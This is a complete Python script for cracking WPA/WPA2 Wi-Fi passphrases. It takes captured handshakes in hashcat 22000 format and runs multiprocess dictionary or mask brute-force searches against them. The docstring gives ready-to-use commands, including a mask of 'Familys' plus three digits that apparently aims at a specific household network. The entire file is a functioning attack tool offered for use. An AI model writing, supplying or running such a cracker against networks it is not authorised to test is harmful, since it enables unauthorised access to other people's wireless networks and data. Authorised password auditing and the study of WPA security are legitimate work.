#!/usr/bin/env python3
"""
wpa_crack.py - Pure-Python, CPU-only WPA/WPA2 cracker for hashcat 22000
(WPA*02 EAPOL) files. No GPU, no hashcat, no Kali required. Uses all CPU
cores via multiprocessing. Runs anywhere Python 3 runs (e.g. a Proxmox VM).

It performs a real dictionary or brute-force (mask) search: each candidate
passphrase is run through the WPA2 key schedule and its MIC compared to the
captured handshake MIC.

    PMK = PBKDF2-HMAC-SHA1(passphrase, ssid, 4096, 32)   # C-backed, fast-ish
    PTK = PRF-512(PMK, "Pairwise key expansion", macs||nonces)
    KCK = PTK[0:16];   MIC = HMAC-SHA1(KCK, eapol)[0:16]  # WPA2 (kd ver 2)

Examples:
    # Dictionary attack across all cores:
    python wpa_crack.py capture.22000 --wordlist rockyou.txt

    # Brute force an 8-digit password (?d = a digit):
    python wpa_crack.py capture.22000 --mask "?d?d?d?d?d?d?d?d"

    # Word 'Familys' followed by 3 digits:
    python wpa_crack.py capture.22000 --mask "Familys?d?d?d"

Mask placeholders:  ?d=0-9  ?l=a-z  ?u=A-Z  ?s=symbols  ?a=all printable
Literal characters in the mask are used as-is. Use ?? for a literal '?'.
"""
import argparse
import binascii
import hashlib
import hmac
import itertools
import multiprocessing as mp
import sys
import time

CHARSETS = {
    "d": "0123456789",
    "l": "abcdefghijklmnopqrstuvwxyz",
    "u": "ABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "s": " !\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~",
}
CHARSETS["a"] = CHARSETS["l"] + CHARSETS["u"] + CHARSETS["d"] + CHARSETS["s"]

# Filled in each worker process by _init so we don't re-pickle per candidate.
_HS = None


def parse_22000(path):
    with open(path, "r", encoding="utf-8") as fh:
        for raw in fh:
            line = raw.strip()
            if not line or not line.upper().startswith("WPA*02"):
                continue
            f = line.split("*")
            eapol = binascii.unhexlify(f[7])
            return {
                "mic": binascii.unhexlify(f[2]),
                "mac_ap": binascii.unhexlify(f[3]),
                "mac_sta": binascii.unhexlify(f[4]),
                "ssid": binascii.unhexlify(f[5]).decode("utf-8", "replace"),
                "ssid_bytes": binascii.unhexlify(f[5]),
                "anonce": binascii.unhexlify(f[6]),
                "eapol": eapol,
                "snonce": eapol[17:17 + 32],
                "kd_version": eapol[6] & 0x07,
            }
    return None


def prf512(pmk, data):
    out = b""
    i = 0
    label = b"Pairwise key expansion"
    while len(out) < 64:
        out += hmac.new(pmk, label + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]


def _init(hs):
    global _HS
    _HS = hs
    # Precompute the fixed nonce/mac blob once per worker.
    _HS["b_data"] = (min(hs["mac_ap"], hs["mac_sta"]) + max(hs["mac_ap"], hs["mac_sta"]) +
                     min(hs["anonce"], hs["snonce"]) + max(hs["anonce"], hs["snonce"]))
    _HS["md5"] = hs["kd_version"] == 1


def _check(cand):
    hs = _HS
    try:
        pmk = hashlib.pbkdf2_hmac("sha1", cand.encode("utf-8"), hs["ssid_bytes"], 4096, 32)
    except Exception:
        return None
    kck = prf512(pmk, hs["b_data"])[:16]
    algo = hashlib.md5 if hs["md5"] else hashlib.sha1
    if hmac.new(kck, hs["eapol"], algo).digest()[:16] == hs["mic"]:
        return cand
    return None


def mask_candidates(mask):
    """Expand a hashcat-style mask into an iterator of candidate strings."""
    pools = []
    i = 0
    while i < len(mask):
        c = mask[i]
        if c == "?" and i + 1 < len(mask):
            nxt = mask[i + 1]
            if nxt in CHARSETS:
                pools.append(CHARSETS[nxt])
            elif nxt == "?":
                pools.append("?")
            else:
                pools.append(nxt)
            i += 2
        else:
            pools.append(c)
            i += 1
    for combo in itertools.product(*pools):
        yield "".join(combo)


def wordlist_candidates(path):
    with open(path, "r", encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            yield line.rstrip("\n")


def main():
    ap = argparse.ArgumentParser(description="CPU-only WPA/WPA2 cracker for .22000 files")
    ap.add_argument("file", help="path to the .22000 hash file")
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--wordlist", help="dictionary file, one candidate per line")
    g.add_argument("--mask", help="brute-force mask, e.g. ?d?d?d?d?d?d?d?d")
    ap.add_argument("--processes", type=int, default=mp.cpu_count(),
                    help="worker processes (default: all cores)")
    args = ap.parse_args()

    hs = parse_22000(args.file)
    if not hs:
        print("No WPA*02 handshake found in file.")
        sys.exit(1)

    print(f"[*] SSID           : {hs['ssid']}")
    print(f"[*] AP  BSSID      : {hs['mac_ap'].hex(':')}")
    print(f"[*] Client         : {hs['mac_sta'].hex(':')}")
    print(f"[*] Encryption     : {'WPA/TKIP' if hs['kd_version'] == 1 else 'WPA2/AES'}")
    print(f"[*] Workers        : {args.processes} core(s)")
    print(f"[*] Attack         : {'wordlist ' + args.wordlist if args.wordlist else 'mask ' + args.mask}")
    print()

    cands = wordlist_candidates(args.wordlist) if args.wordlist else mask_candidates(args.mask)

    start = time.time()
    count = 0
    found = None
    # chunksize batches candidates to workers to cut IPC overhead.
    with mp.Pool(args.processes, initializer=_init, initargs=(hs,)) as pool:
        for result in pool.imap_unordered(_check, cands, chunksize=256):
            count += 1
            if result is not None:
                found = result
                break
            if count % 5000 == 0:
                rate = count / (time.time() - start)
                print(f"\r[*] tried {count:,}  ({rate:,.0f}/s)", end="", flush=True)
        pool.terminate()

    elapsed = time.time() - start
    print()
    if found is not None:
        print("=" * 52)
        print(f"[+] CRACKED  SSID '{hs['ssid']}'  =>  {found}")
        print(f"[+] {count:,} candidates in {elapsed:.1f}s")
        print("=" * 52)
        sys.exit(0)
    else:
        print(f"[-] Exhausted {count:,} candidates in {elapsed:.1f}s. No match.")
        sys.exit(2)


if __name__ == "__main__":
    main()
